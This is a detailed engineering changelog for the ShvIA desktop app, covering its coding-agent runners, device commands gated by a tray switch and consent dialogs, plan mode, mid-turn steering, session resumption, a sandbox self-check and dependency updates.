  - 7 `contas_claude` tests use the POSIX fixture `/home/dev`, which is not an absolute path on Windows, so `dir_valido`
    rightly refused it. They are Unix-only, and a Windows test of `dir_valido` with `C:\Users\dev` replaces the coverage
    of that one function.
  - 2 engine tests: one expected `codex-runner/install.sh` in a message that on Windows says `codex-runner\install.ps1`; the
    smoke test looked the runner up with `resolve_bin`, which never finds it on Windows (the installed runner is `node` +
    `codex-runner.mjs` under `%LOCALAPPDATA%`), instead of `resolve_runner`, the lookup `spawn` and `engine_status` use.
  Nothing outside `#[cfg(test)]` code changed.

## 1.12.3 - a device command the agent stopped waiting for is refused instead of acted on

Found reading SHVIA-WEB #454 (the server half of the device commands) against ADR-039. The server waits `prazo_s` for
the page's answer, 180 s for `files.pick` and `screen.snapshot`, and then the agent moves on; the desktop had no clock of
its own, and a native dialog cannot be closed from outside. A person who left and came back would click "Capturar a tela"
for a request nobody was waiting for, and the screen was captured and posted for nothing.

- **`PRAZO_DO_PEDIDO` = 170 s, from the moment the request reaches the desktop.** Past it the answer is `expirou`:
  the capture is not taken if the dialog is answered late, a capture that finishes late (on GNOME the portal's own dialog
  waits for the person too) is dropped on the desktop and never sent, and the files a late picker returns are not read.
  It sits below the server's 180 s on purpose and a test holds that relation; the number lives in the other
  repository, so ADR-039 says it has to move with it.
- The capture dialog now says the request is valid for about 3 minutes.
- Tests: the boundary (exactly at the ceiling still acts), the relation to 180 s, the dialog text, and a source check that
  the request is checked after the dialog and before the capture, again after it, and that both `files.pick` and the
  picker carry the limit. Five reversals were run one by one; **three stayed green** on the first version of that source
  check, because `if false && vencido(…)` still contained the name it looked for, so it now requires the exact guard
  (`if <condition> {`), and every reversal turns a test red.
- Docs: ADR-039 ("A request has a ceiling of its own", the error list, the running-app check), `docs/funcionalidades.md`.

### The page can hand the desktop the seconds that are left

Asked for by SHVIA-WEB #454, after the two halves were read against each other: a fixed 170 s counted from the bridge
leaves a margin of `10 s − latency` against the server's 180 s (the server's clock starts at its emit, ours when the
page hands the request over), so it holds today but not by construction. `aparelho(comando, motivo, args, restante)`
now takes a fourth argument, an integer in seconds.

- **The ceiling of a request is the smaller of `restante` and 170 s**, counted from the bridge. `restante` of 0 or less
  answers `expirou` before anything opens: no dialog, no picker, no notification, no info. **Absent, or anything that is
  not an integer** (a string, a float, `null`), **means 170 s**: the stricter-or-equal side, never a longer wait. A shell
  older than this one ignores the argument, which is why the page can already send it.
- The capture dialog says the real time: "cerca de 3 minutos" on a fresh request, seconds when little is left.
- Tests: the smaller of the two, a `restante` above 170 never lengthens the wait, 0 and negatives are already out, values
  that are not integers fall back to 170, the dialog text for 170, 120 and 45 s, the boundary against a shorter ceiling,
  and the source check now also requires the exact `let Some(teto) = … else { return … expirou` guard before any command
  and `teto` (not the constant) in all three places that count time. **Seven reversals, one by one, each turned a test
  red.**

## 1.12.2 - tauri goes to 2.12.0 with its plugins and the Windows pair, with no code change

Dependabot #97, #95 and #96 taken into versioned commits, as `docs/build.md` ("Dependabot") requires. The PRs stay open:
Dependabot closes them by itself when `master` no longer needs them, and closing one by hand would stop it proposing that
update again.

#97 as proposed does not build: its `Windows (clippy, cross-compiled)` job is red. Reproduced here on
`x86_64-pc-windows-gnu`: `windows_ipc.rs:88`, `&ICoreWebView2WebMessageReceivedEventHandler: Param<…>` is not satisfied.
tauri 2.12.0 brings wry 0.57, whose `webview2-com-sys` 0.39 and `windows-core` 0.62 are not the 0.38 and 0.61 our own
direct dependencies were matched to, so there are two copies of `windows-core` and the handler built from one is passed
to a call of the other. It is the "alone" failure measured on 24/09 (1.6.49), and the `Cargo.toml` note said the cure: move
them together with tauri. That is what this does.

- **Moved together:** `tauri` 2.11.6 → 2.12.0, `tauri-build` 2.6.3 → 2.7.1, the plugins (`opener` 2.6.0, `dialog` 2.8.0,
  `notification` 2.5.0, `autostart` 2.6.0, `window-state` 2.5.0, `updater` 2.13.0, and the two held on a line by `~`:
  `global-shortcut` 2.3.2 → 2.4.0, `deep-link` 2.4.10 → 2.5.0), plus our own `webview2-com` 0.38 → 0.39 and `windows`
  0.61 → 0.62. No source file changes: only comments that named wry 0.55 and the old pair.
- **Checked here:** Windows clippy cross-compiled with `-D warnings` (it was the red job), Linux `cargo test --locked` (196)
  and clippy, and the `prova:*` rulers. For macOS the crates matched to wry still resolve to one version each
  (`objc2` 0.6.4, `objc2-web-kit` 0.3.2); compiling it is CI's.
- Two copies of `windows` 0.61 remain in the tree (`tauri-plugin-opener`, `tauri-winrt-notification`); neither touches the
  WebView types, so they coexist. The plugins' release notes are about their JavaScript API and `windows-rs`; this app
  drives them from Rust only.
- **Not measured:** the Windows bridge has still not run on a Windows machine (the owner's validation covers it), and the
  quick window's shortcut and the `shvia://` links have still not been exercised in a running app (ADR-038 has the check).
- ADR-038's consequence about the pinned plugins now says when and how they moved.

### The Claude runner's SDK goes to 0.3.285, and the steer is measured again

Dependabot #95, `@anthropic-ai/claude-agent-sdk` `^0.3.282` → `^0.3.285`, with its lockfile. The steer of 1.11.0 rests on
the SDK's `streamInput` with `priority: "next"`, so a new SDK is not taken on the unit tests alone (they use a fake
query): the REAL runner was driven against the REAL SDK 0.3.285 (Haiku, a 4 s `sleep` tool call, the correction sent
right after the call started). Result: `tool_call` → `steer` → `tool_result` → `steer_applied` → ONE `turn_done`, and the
answer obeyed ("The command printed DONE. BANANA."), the same as on 0.3.258. `prova:politica` and `prova:runner` pass.

### The root npm group follows tauri to 2.12.0

Dependabot #96: `@tauri-apps/api` 2.11.1 → 2.12.0 and `@tauri-apps/cli` 2.11.5 → 2.12.0, with the root lockfile. They go
with the crate (the CLI and the crate are meant to be the same minor), so this commit comes after the one that moves
tauri. The shell's own `src/` calls only what `@tauri-apps/api` kept; `npm run build` and the rulers pass.

## 1.12.1 - the Claude runner's hono goes to 4.13.12, past the serveStatic path-bypass fix

Dependabot #93, taken into a versioned commit as `docs/build.md` ("Dependabot") requires. `hono` is not a direct
dependency of `claude-runner`: it comes through `@modelcontextprotocol/sdk` (`^4.11.4`) and `@hono/node-server`
(peer `^4`), so only `claude-runner/package-lock.json` changes — 4.13.5 → 4.13.12. 4.13.11 carries the security fix for
`serveStatic` decoding the request path twice (middleware bypass on static paths); the runner does not import
`serveStatic`, so this is hygiene, not an exposure. The lockfile's own root `version`, which was left at 1.10.1 (it is
not one of `sync-version`'s carriers), now matches `claude-runner/package.json`.

## 1.12.0 - the agent can ask this machine for four device commands, behind a tray switch the page cannot reach

OpenClaw comparison item `aparelho-no`, the desktop half (ADR-039). The agent runs on the server; this release is what
the machine allows when the page asks on its behalf, through one new bridge action, `aparelho(comando, motivo,
args)`, and `aparelhoStatus()`. The shell declares `recursos.aparelho`. The round trip (a server tool that pauses the
turn, asks the page and waits) is SHVIA-WEB's and does not exist yet, so nothing calls these commands today.

- **Four commands, a closed list:** `device.info` (OS, architecture, app version, Linux session type; no host name,
  user name or path), `system.notify`, `files.pick` (the native picker, titled with the agent's reason: the pick is the
  consent) and `screen.snapshot` (the whole screen as PNG, up to 10 MB). Any other name is refused before anything runs.
- **The tray switch "Comandos de aparelho para o agente", off by default.** It lives in `tray.json`, which no bridge
  action writes, so a script on the page cannot turn it on; only a literal `true` does. Off, every command answers
  `codigo: 'desligado'`.
- **A native dialog before every capture,** quoting the agent's reason as the agent's unverified words and saying the
  image goes to the ShvIA server. No "always allow".
- **The capture uses each platform's own mechanism, no library** (`xcap` would bring PipeWire and xcb): the XDG portal
  over `zbus` on Linux (already in the tree), `screencapture` on macOS, .NET's `CopyFromScreen` through PowerShell on
  Windows. Measured on GNOME 48: with an empty parent window the portal fails at once (response 2), so the window's X11
  id is passed; after GNOME's own dialog the PNG arrived, and the file GNOME leaves in `~/Pictures/Screenshot.png` is
  deleted once read. Wayland (interactive portal), macOS and Windows are compiled by CI and not yet run.
- Tests: the switch is born off and only a literal `true` turns it on; the dialog attributes the reason to the agent;
  `device.info` carries nothing that identifies the person; X11 passes the window and anything else asks
  interactively; the portal's answer tells a refusal from a failure; and a source check that the switch guard comes
  before every command and the dialog before the capture (it first stayed green with `if false && …` in the guard,
  so it now matches the whole guard). An ignored test captures through the real portal.
- `zbus` and `raw-window-handle` join the Linux section of `Cargo.toml` and Dependabot's ignore list, like the other
  crates matched to tauri's tree (`prova:dependabot` refused them until they were there). Neither adds a package to
  `Cargo.lock`.
- Docs: ADR-039, `docs/funcionalidades.md` (Phase 10), `.continue/estado-atual.md`.

### ADR-039 says how to check the commands on a running app

Five steps from the page's console (the switch off, then on; each command; refusing and accepting a capture; nothing
left behind), since nothing on the server calls the commands yet. Linux X11 was checked on 01/10; Wayland, macOS and
Windows are not.

## 1.11.0 - both Code-mode engines take a correction in the middle of a turn

OpenClaw comparison item `steer`, the Code-mode half (the site chat's half is SHVIA-WEB 2.111.55). What the person
types while the agent works used to wait in the runner's queue for the whole turn to end. Both runners now take
`{"type":"steer","text"}` and put it INTO the turn in flight; the desktop bridge forwards the line unchanged, and the
page side (sending `steer` while the agent works) is SHVIA-WEB's `code-mode.js`. Same contract on both engines:
`steer_applied` when the turn read it, `steer_deferred` when it could not — handed back, never as `error`, and NOT run
by the runner: the page puts it at the front of its own queue, which owns the turn bookkeeping (the queue chips, the
Run's accounting). With no turn running a steer is just the next message. The shell declares `recursos.orientar`
(`shim.rs`), so a page sends `steer` only to a desktop whose runners know it: an older runner warns "not recognised"
and the correction would be lost.

### Codex — `turn/steer`

- New host message `{"type":"steer","text"}`. With a turn running, it goes into that turn by id (`expectedTurnId`
  from `turn/start`'s answer) and the runner answers `steer_applied`. Refused by the server (the turn just ended,
  or a review/compact turn) it is handed back with `steer_deferred` — never as `error`, which the bridge reads as
  "turn over". With no turn running it is a normal message. A steer sent right after the message
  waits for the turn's id instead of being deferred.
- `turn/steer` joins the payload schema check (`esquema.mjs`); the bundled schema already had `TurnSteerParams`.
- Doc: `codex-runner/README.md` ("Steering the turn in flight"). Test: `orientar.test.mjs`, 4 cases, the real runner
  against a fake app-server; added to `prova:politica`.
- The page side (sending `steer` while the agent works) is SHVIA-WEB's `code-mode.js`; the desktop bridge forwards the
  line unchanged.

### Claude — `streamInput` with `priority: "next"`

- Measured against the real Agent SDK (0.3.258) on 01/10/2026: Haiku, a 4 s `sleep` tool call, the correction pushed
  during it. The model read it before its next request and the turn ended with ONE result that obeyed it — also with
  the plain-string prompt, so text turns keep `montarPrompt`'s string path. Then the REAL runner end to end: `tool_call`,
  steer, `tool_result`, `steer_applied`, one `turn_done`, and the answer obeyed.
- 🔴 `streamInput` resolving does not mean the model read it: a correction that lands while the model writes its LAST
  message is never consumed. So `steer_applied` waits for the main conversation's NEXT model request (`message_start`
  without `parent_tool_use_id`); unconfirmed at the end of the turn, it is deferred.
- The rules live in the new pure `orientacao.mjs` (the runner acts on import and CI has no SDK), tested by
  `orientacao.test.mjs` (5 unit + 1 source check of the wiring), added to `prova:politica`. Both installers copy the
  new module (`install.sh`, `install.ps1`, and `prova-instaladores-ps1.mjs`'s list).

## 1.10.2 - the Codex runner forwards the agent's plan, which ShvIA's Code mode shows in its Tasks tab

The owner, 30/09/2026: the agent's own task list in Code mode, as opencode shows it. SHVIA-WEB gains
a Tasks tab; Claude's `TodoWrite` already reached it, and the SHVIA engine gains `todo_write`
(SHVIA-CODE 0.13.0). The Codex app-server publishes its plan as `turn/plan/updated`, and the runner
dropped it.

- `traduzirNotificacao` turns `turn/plan/updated` into `{type: "plan_update", plan[{step, status}],
  explanation}` (at most 50 steps; a malformed notification gives an empty plan, never a throw).
- Doc: `codex-runner/README.md` ("The agent's plan"). Test: 1 new in `protocolo.test.mjs` (23 pass);
  against master's `protocolo.mjs` it fails.

## 1.10.1 - the Code tab's "New chat" request is specified in the queue

Documentation only. On the Code tab, "New chat" should clear the window and open an item in the
history below, as it does on the Chat tab, and today it does not. The owner asked for it on
30/09/2026 and called the button decorative.

The specification is `.continue/NOVO-CHAT-ABA-CODE-20260930.md`, with the acceptance criteria and
the diagnosis read in SHVIA-WEB's `origin/master`:

- The sidebar's `#reset-button` and the rail's `+` are visible on the Code face but call the Chat
  tab's `resetChat()`, which clears a hidden window and also resets the Chat's active
  conversation.
- The folder card's "New chat" ends the agent but, by an earlier decision, keeps the timeline,
  and draws nothing at all when the timeline is empty.
- The request reverses that earlier decision, so the note states the condition that keeps its
  original reason alive: nothing that was in the window may disappear from the history.

The change itself is in SHVIA-WEB, not here, so there is no Desktop code in this version. The
item sits in `.continue/` because the behavior does not exist yet; it leaves when it does. It is
listed in `.continue/README.md` and as pending item 5 of `.continue/estado-atual.md`.

## 1.10.0 - a global shortcut shows a quick ShvIA window over any app, and shvia:// links open the app at the chat

Queue item I3 (`atalho-rapido`), from the owner's OpenClaw comparison page. Decision in ADR-038.

- **The quick window.** `Ctrl+Shift+Espaço` (`⌘⇧Espaço` on macOS) shows a small ShvIA window
  (520×680) above the other apps, on the screen the pointer is on, centered with its top at 22 %
  (OpenClaw's `QuickChatPlacement.swift`). The same shortcut, or closing it, puts it away. It is
  hidden, never destroyed, so the conversation is still there the next time. It is the ShvIA chat
  page itself, with the same navigation perimeter and bridges as every window (`rapida.rs`,
  `build_shvia_window`).
- **What was not copied from OpenClaw, and why.** It does not hide when it loses focus: the
  page's native file picker takes the focus, and the window would vanish mid-attach. Escape stays
  the page's, which uses it to close its own dialogs.
- **The shortcut is picked in the tray** ("Atalho da janela rápida"): three chords or "Desligado",
  stored in `janela-rapida.json`. A missing or unknown value is the default, never "off". A chord
  another program holds is reported in the tray and by a notice when chosen; the app starts
  anyway. On Wayland no app can take a global shortcut, and the tray says so and names the way:
  a system shortcut for `xdg-open shvia://rapida`.
- **`shvia://` links** (`esquema.rs`), a closed list:
  - `shvia://` and `shvia://abrir` bring the app forward;
  - `shvia://rapida` toggles the quick window;
  - `shvia://chat?q=texto` opens a window at the chat with the text in the composer, **not sent**
    (SHVIA-WEB's `/chat?q=`);
  - `shvia://configuracoes/<secao>` opens a settings section.

  Anything else brings the app forward and is logged by scheme and host only. Nothing a link does
  runs anything, so there is no confirmation (OpenClaw's `agent` link runs, and asks). A prompt
  over 8 000 characters is refused whole, never cut. At most one link window every 2 s. The link
  never picks the server or the path: the local shell repeats the check (`destino()` in
  `src/main.ts`), and a test keeps the two rules written alike.
- **The quick window does not count as one of the app's windows** (`rapida::normais`): not for
  "the last window closes to the tray", the tray's "Abrir o ShvIA", the second instance, the
  About menu or the macOS Dock. When the last real window is destroyed, it goes too, so the app
  ends as it did before instead of running with nothing on screen.
- **Plugins pinned to the tauri 2.10 line:** `tauri-plugin-global-shortcut ~2.3.2` and
  `tauri-plugin-deep-link ~2.4.10`, plus the `deep-link` feature of the single-instance plugin,
  which hands a link to the running instance. Their next minors require tauri 2.12. Measured: the
  unpinned `cargo add` moved tauri 2.11.6 → 2.12.0 and 60 crates, including `windows` 0.62 and
  `webview2-com` 0.39, the pair that breaks the Windows build (1.6.49). Pinned, the lock only
  gains the new crates. No capability declares either plugin (ADR-001).

Measured:

- `cargo test`: 185 passed, 18 of them new — the routes, the encoding, the refusals, the
  throttle, the toggle's four states, the placement and the stored choice;
- `cargo clippy --all-targets` is clean on Linux and on `x86_64-pc-windows-gnu`;
- `cargo deny check` passes;
- `tsc --noEmit` passes.

NOT measured: the running app. Nobody has pressed the shortcut or clicked a link yet — no
display session was driven from here. The check on the three systems is in ADR-038.

## 1.9.0 - a plan turn reads and presents a plan, and writes and runs nothing, on both runners

The owner, 26/09/2026: "we also need a planning mode in Code, where the agent does not execute
or write, and only presents the plan", and it goes in the Approval options. SHVIA-WEB's
Approval gains "Plan" (Manual · Edit · Auto · Plan). This is the shell's half: the page cannot
enforce it alone. At the Auto level the RUNNERS release reads, in-folder edits and safe commands
without a card, so a plan kept only by the page would be a polite request to the model.

- **Per turn, never per process.** The page sends `plano: true` on the user message. Switching
  Plan → Auto to execute keeps the same session, with the plan in its memory. The level from
  `spawn` (`--aprovacao`) never reached a running Claude runner anyway.
- **Claude runner:** `decidirNoPlano` (politica.mjs) denies every tool outside `LEITURA` in the
  hook, BEFORE `decidir`. That puts it before any level, card, Auto or "trust this project"
  that could release the write. Reads still go through `decidir`, so the fence holds. The deny
  reason tells the model to present the plan.
- **Codex runner:** a plan turn starts with `sandboxPolicy: {type: "readOnly"}`. `turn/start`
  overrides last "for this turn and subsequent turns", so the next turn puts back the policy
  `thread/start` REPORTED (`sandboxDoTurno`, protocolo.mjs). A policy typed by hand would drop
  what the user's config.toml granted. `approvalPolicy` is untouched: `never` still never
  reaches the wire, and an escalation request reaches the page, which refuses it in Plan.
- **anna** needs nothing. It ignores the field (it reads the message as a JSON value), and
  every write and command of it is a gate the page refuses in Plan.
- **The shim declares `recursos.plano`**, so the page offers Plan to Claude and Codex only on a
  shell that enforces it.
- **A message without `plano`, or with anything but `true`, is the turn of before**, byte for
  byte.

Measured: `prova:politica` has 69 tests, all passing:

- `decidirNoPlano` passes every read and refuses edits, `Bash`, the network, `Task`, MCP tools
  and an unknown tool;
- `sandboxDoTurno` is covered in its four cases;
- `codex-runner/plano.test.mjs` runs the REAL runner against a fake app-server that records
  every `turn/start`. Plan → normal → normal gave `readOnly`, then exactly the thread's reported
  policy (network and extra root included), then no override. `approvalPolicy` never appears;
- `claude-runner/plano.test.mjs` is a declared source check of the three wires: the reader keeps
  `plano` only when it is `true`, the pump passes it to `runTurn`, and the hook asks the plan
  rule before `decidir`, with a deny and never a card. The hook calls it UNCONDITIONALLY, with
  the turn's mode: the first version sat behind `if (turnoPlano)`, and a reversion to
  `if (false && turnoPlano)` stayed green. Nine reversions are now red, among them four ways
  of skipping the rule in the Claude hook.

**A Plan session survives a reload as Plan.** `info_da_sessao` (1.8.2's reload) accepted only
`auto`, `edit` and `manual`, so a Plan session that a page took back with no snapshot came back as
Manual: its cards would offer to run what Plan refuses. `plan` now passes, with a test line.

## 1.8.2 - an agent survives a reload of its window, and the next page takes it back

The owner, 26/09/2026: *"um reload na tela … ao voltar, o agente parou"*. 1.8.0 (several sessions
per window) was half of it: a new document in the window (the reload menu, the offline bar,
SHVIA-WEB's locale change, a link to an admin page) still kills every agent of the window, a
decision of 1.6.11. Now the shell lets go of the agent and the next page takes it back.

This was meant to ship inside 1.8.0 as its second commit (PR #81). #81 was stacked on #79 and was
merged into #79's branch instead of `master`, so 1.8.0 was published without it. It was re-cut as
1.8.1 (PR #83), and 1.8.1 went first to the Shield identity. It ships here, unchanged apart from the
version numbers it cites.

- **A session can be resumable.** `spawn({..., sessao, retomavel: true, meta: {projectId,
  rotulo}})`. The page promises it will come back for the session after a reload. Only a named
  session can be resumable, and `meta` passes filtered (`info_da_sessao`): a project id of
  `[A-Za-z0-9_-]` and a name with no control character.
- **A new document lets go of the resumable sessions** (`soltar_janela`, called from the
  page-load hook where `kill_one` was). They keep working, and the others end as before.
- **Every engine line is numbered and logged** (`Registro`, up to 8 MB per session), and eval'd
  only while a page is attached. Each event carries `evt.seq`. Nothing reaches a page that did not
  ask: the defect 1.6.11 closed stays closed.
- **The next page takes the sessions back.** `sessions()` lists the window's resumable sessions:
  - `seq`: the last line number;
  - `ocupado`: whether a turn is in flight;
  - `abertos`: the gates and Run stops still unanswered, as the engine sent them;
  - `info`: project, name, folder, engine and approval mode.

  `attach(sessao, desde)` replays the lines after `desde`, in order, then goes live. The answer
  says `lacuna` when some of them were dropped from the log.
- **No page for a while.** After 15 s, a gate or Run stop still waiting produces one native notice
  (*"O agente está esperando você"*), and so does a turn that ended (*"O agente terminou o que
  você pediu"*). An idle agent that no page came back for is ended after 10 minutes. An agent
  that ended on its own keeps its `exited` for 30 minutes, for the next page to learn it.
- **A line from a generation that is no longer the live one is dropped.** Until now, a respawned
  or ended engine's last lines still reached the page, where they could only be taken for the new
  session's.
- `recursos.retomada` tells the page the shell can do this. A page that does not declare
  `retomavel` sees a reload end its agents as before.

Measured: `cargo test --locked` gives 167 passed and 1 ignored (the live Codex smoke). Nine tests are
new (`tests_retomada`), and the engine side runs real processes:

- a reload lets go of the resumable session, ends the other, and leaves another window alone;
- the page that comes back gets what it missed, in order, and nothing it had;
- a line of an old generation stays out of the new one's log;
- `ocupado` and the open requests follow both directions;
- a full log drops the oldest lines and says so;
- an end with no page waits for the next page, and an end with a page does not linger;
- the pass ends the idle session, notifies the waiting one once and spares the working one;
- the end-of-turn notice comes only after a reload's worth of time;
- `meta` passes filtered.

The ruler on the page-load hook now guards the let-go (`documento_novo_na_janela_solta_os_agentes_dela`).

## 1.8.1 - Apply the bipartite Shield identity to the ShvIA desktop app

The desktop splash and native package icons now use ShvIA's selected Shield identity:
the graphite and titanium shell, cobalt left hemisphere and six orchestration nodes.
The previous Portal vectors and every replaced native icon are preserved under
`brand/versao2-portal/`.

## 1.8.0 - a window keeps one agent per session, so switching project stops killing the one at work

The owner asked for it on 25/09/2026: in Code mode, give a command, go to another project or
chat, and the command keeps working. It could not. The bridge held **one engine process per
window**, keyed by the window's label, so the page's project switch had to kill the agent before
the next project could have one (`aplicarPasta` → `resetSession` → `bridge.kill()` in
SHVIA-WEB's `code-mode.js`).

This is the shell's half. The page's half (keeping each project's session and filing the events
of the ones off screen) is a SHVIA-WEB change, and it switches on only where this shell says
`recursos.sessoes`.

- **`Sidecars` is keyed by window + session** (`chave(label, sessao)`, U+001F between the two).
  `spawn({..., sessao})` starts a named session; `send(o, sessao)` and `kill(sessao)` address it.
  A respawn of the same session still replaces it, and the other sessions of the window keep
  working.
- **Every event carries the session it came from**: stdout lines and `exited` reach `_emit`
  with the name, and the shim sets `evt.sessao`.
- **A page that names no session gets exactly the old behaviour.** The empty name is the old
  key (the label), and the shim adds no field, so today's page and a page that never reads the
  flag behave as before.
- **A reload or closing the window still ends every session of that window**, and only that
  window's. The close guard (`tem_sessao`) now counts any of them.
- **The session name is untrusted input**: at most 64 characters of `[A-Za-z0-9_.:-]`
  (`sessao_valida`), refused with `sessao_invalida` otherwise, so it can neither break the key
  nor the `_emit` string.
- **At most 8 sessions per window** (`MAX_SESSOES_POR_JANELA`): each one is an engine process,
  and the Claude runner starts a `claude` CLI of its own. A ninth new session is refused with
  `sessoes_demais`; a respawn of an existing one always fits.

Measured: `cargo test --lib code_bridge` gives 75 passed and 1 ignored (the live Codex smoke,
which needs `codex-runner/install.sh`). Seven tests are new (`tests_sessoes`) and run real
processes:

- two sessions of one window coexist;
- stopping one does not touch the other, and the stopped one really ends;
- a line reaches only the session it names;
- closing a window ends all of its sessions and none of another window's;
- only a new session counts against the cap;
- a name is refused when it could break the key or the `_emit` string;
- a page that names no session gets the old key.

## 1.7.3 - the Windows build names its --config file as literal text, which npm's npx.ps1 can re-run

1.7.2's rebuild on the same machine (26/09/2026) stopped at `[3/4] Tauri build` in one second:
`A variável '$script:TauriConfigFile' não pode ser recuperada porque ainda não foi definida`,
raised from `C:\nvm4w\nodejs\npx.ps1`.

- **Cause:** with nvm4w, `npx` resolves to npm's `npx.ps1`, not `npx.cmd`. That shim reads the
  caller's statement as text and runs it again with `Invoke-Expression`, in its own scope, under
  `Set-StrictMode -Version Latest`. `$script:` then meant the shim's script scope. `npx tauri build`
  with no variable, as before 1.7.2, never met this.
- **Fix:** the call is `npx tauri build --config src-tauri/target/build-local.tauri-config.json`,
  a path relative to the repo root the script starts in. The CLI reads it while parsing the
  arguments, before it changes into `src-tauri` (tauri-cli 2.11.5).
- **`prova:ps1`:** the call must name that exact path, the file must be written to it, and no
  `npx` line may hold a `$`. Measured against the three versions: 1.7.1 fails (assigns
  `$env:TAURI_CONFIG`), 1.7.2 fails (variable in the `npx` line), 1.7.3 passes. The pwsh cases
  still did not run here; the Windows rebuild is the proof.

## 1.7.2 - the Windows build passes its Tauri override as --config, the only place the bundler reads it

The first real Windows build (26/09/2026, no `anna` on PATH) compiled the Rust for 13 minutes and
then failed in the bundler: `resource path binaries\anna-x86_64-pc-windows-msvc.exe doesn't exist`.

- **Cause:** since 1.6.50, `build-local.ps1` put its override (`externalBin: []` with no engine
  staged, `createUpdaterArtifacts: false` with `-NoSign` and no key) only in `$env:TAURI_CONFIG`.
  tauri-build and tauri-codegen read that variable, so the compile passed. The CLI does not: it
  builds the bundle config from `tauri.conf.json`, the platform file and `--config` only
  (tauri-cli 2.11.5, `helpers/config.rs`). `build-local.sh` always used `--config`.
- **Fix:** the override is written to `src-tauri\target\build-local.tauri-config.json` (UTF-8, no
  BOM) and passed as `npx tauri build --config <file>`. A file, not inline JSON: Windows
  PowerShell 5.1 strips the double quotes inside a native argument. A `TAURI_CONFIG` the person
  set is passed the same way, since the bundler ignored it too.
- **`prova:ps1`** measured the JSON and never whether it reached `tauri build`, so it passed on
  the broken script. Two new cases: the file is the exact JSON without a BOM, and the build call
  carries `--config` and never assigns `$env:TAURI_CONFIG` (fails on 1.7.1, passes now). The pwsh
  cases were not run here (no pwsh on this machine); the Windows rebuild is the real proof.

## 1.7.1 - the app ships both runners and brings an installed one up to date at every start

The app updates itself; the runners it drives did not. They live outside it, where their
installers leave them, and changed only when someone ran an installer by hand.

- **Measured on the owner's machine on 25/09/2026, with the app at 1.6.58:** the `codex-runner`
  was 1.4.34 (09/09) and did not know `--modelos`. So the Codex engine listed no model and no
  effort, and locked both selectors on "Codex indisponível" ("Atualize o codex-runner para listar
  os modelos"). The `claude-runner` was from 21/08. The app could not have fixed the Codex one:
  it shipped only the Claude runner.
- **The app now ships the Codex runner too** (`bundle.resources`: its modules, `package.json`, both
  installers and the protocol schema).
- **At every start, in the background** (`code_bridge/atualizacao.rs`), each installed runner is
  compared with the one the app brought:
  - not installed: nothing, since the first install stays the button's;
  - older, or the same version with different files: reinstall with the bundled installer, plus a
    native notification;
  - newer: nothing, since a runner installed by hand is not downgraded.

  The Codex runner's comparison includes the `politica.mjs` copy it imports from
  `../claude-runner`.
- **One install per runner at a time.** The "Instalar runner" button and the start share one lock.
  The model catalogues wait for an install in progress, and a session refuses to start on a runner
  being rewritten, with a message saying so.
- **`build-local.sh` reuse:** `codex-runner/` joins the freshness check. `prova:reuso` caught it:
  a commit that changed only the Codex runner would have shipped the old bundle.
- **ADR-036.** Notes in `docs/funcionalidades.md` and the two engine guides. A doc comment
  orphaned at the top of `login.rs` since the 1.6.41 split moved to the function it describes.

Tests: 9 new in `atualizacao`, and the bundle ruler now requires the Codex runner's files. Six
reversal proofs, each red on the expected test:

- same version with different files ignored;
- a file missing on one side counted as different;
- the policy copy left out;
- versions compared as text;
- the start ignoring the button's lock;
- the Codex installer dropped from the bundle.

`cargo test --lib` 150 passed; clippy `-D warnings` clean. `prova:*`: 19 pass, and 2 are NOT
MEASURED here (`prova:ps1`, `prova:instaladores-ps1`: no `pwsh` on this machine; CI runs them, and
no `.ps1` changed).

Renumbered from 1.6.60 (PR #76) on 25/09/2026: the owner asked for the next desktop commit to be 1.7.0.

## 1.7.0 - links to SHVIA-WEB stop depending on the case of the folder on disk

The owner answered `dir-case` with "Script que aceita os dois". Measured again on 24/09, the
problem is smaller than on 23/09. No script resolves a sibling repository's folder any more:
`stage-anna.mjs` only names `../SHVIA-CODE` in a help message, which now names both spellings.
What was left are 8 markdown links of the form `](../../SHVIA-WEB/docs/…)`, in `docs/decisoes.md`
and `.continue/README.md`. They resolve only where the folder on disk has that exact case (this
machine has `SHVIA-WEB`, a fresh clone is `shvia-web`), and never on GitHub, where they point
outside the repository.

- **The 8 links are GitHub URLs now** (`https://github.com/samirhvbr/shvia-web/blob/master/…`).
  Both targets were checked on the remote's `master`. They work from any disk and on GitHub.
- **A ruler keeps it that way:** `nenhum_link_relativo_para_repositorio_vizinho` (in `lib.rs`)
  fails on any markdown link that climbs out of the repository into a `SHVIA-*`/`shvia-*`
  folder. Code spans and fenced blocks are skipped, because they quote the pattern — this entry
  does, and the ruler's first version failed on it. Reversal measured: one real link put back
  fails it, with the file and line.

Renumbered from 1.6.59 (PR #75) on 25/09/2026: the owner asked for the next desktop commit to be 1.7.0.

## 1.6.58 - the Codex sandbox proof refuses a command that never ran

The Codex runner refuses to start unless its sandbox holds. It asks the `codex` app-server to
write outside the project under `workspaceWrite`, and a non-zero exit meant "held". That proof
had no control, and so a command that never ran was read as a sandbox that works.

- **Measured on 24/09/2026 with the real `codex` app-server:** the probe pointed at a program
  that does not exist came back `exitCode: 101`, "Failed to execvp … No such file or directory",
  and the runner started with its sandbox "confirmed". A program that does not exist is exactly
  what `/bin/sh`, the probe's shell, is on Windows. Today that path is unreachable there, because
  `codex` itself does not start on Windows. The next commit of this version makes it start, which
  is why this one comes first.
- **The proof now runs a control first:** a write INSIDE the project, which the sandbox allows,
  must exit 0. Only then does a refused write outside mean the sandbox held. The commands come
  from `codex-runner/plataforma.mjs`, per OS: `/bin/sh` as before, and `cmd.exe` on Windows. The
  target outside is `os.homedir()` instead of `$HOME`, which Windows does not set; the old
  fallback, `/root`, is nobody's home.
- Measured end to end, with the real app-server:
  - Normal: the runner starts, and the control leaves nothing in the project.
  - The probe's shell missing: the runner refuses, with exit 3 and a message that names the
    control. It used to start.
  - The sandbox turned off (`dangerFullAccess`): it refuses, as before.
- `plataforma.test.mjs` joins `prova:politica`. `plataforma.mjs` is a new local module, so it
  joins the `cp` of `install.sh` and the `$Files` of `install.ps1`. `prova:instalador` flagged it
  missing from both before the lists were updated.
- **`codex` starts on Windows.** The npm install of the Codex CLI is a `codex.cmd` shim, and Node
  does not run a `.cmd` without a shell (ENOENT, and EINVAL since Node 20.12.2), so the Codex
  engine could never start there. `resolverCodex` (in `plataforma.mjs`) turns the shim into what
  it runs: `node` with the `node_modules\@openai\codex\bin\codex.js` next to it. A native
  `codex.exe` on PATH wins, a shim without its `codex.js` is not trusted, and `SHVIA_CODEX_BIN`
  still overrides everything. Linux and macOS still spawn `codex`. Five cases in
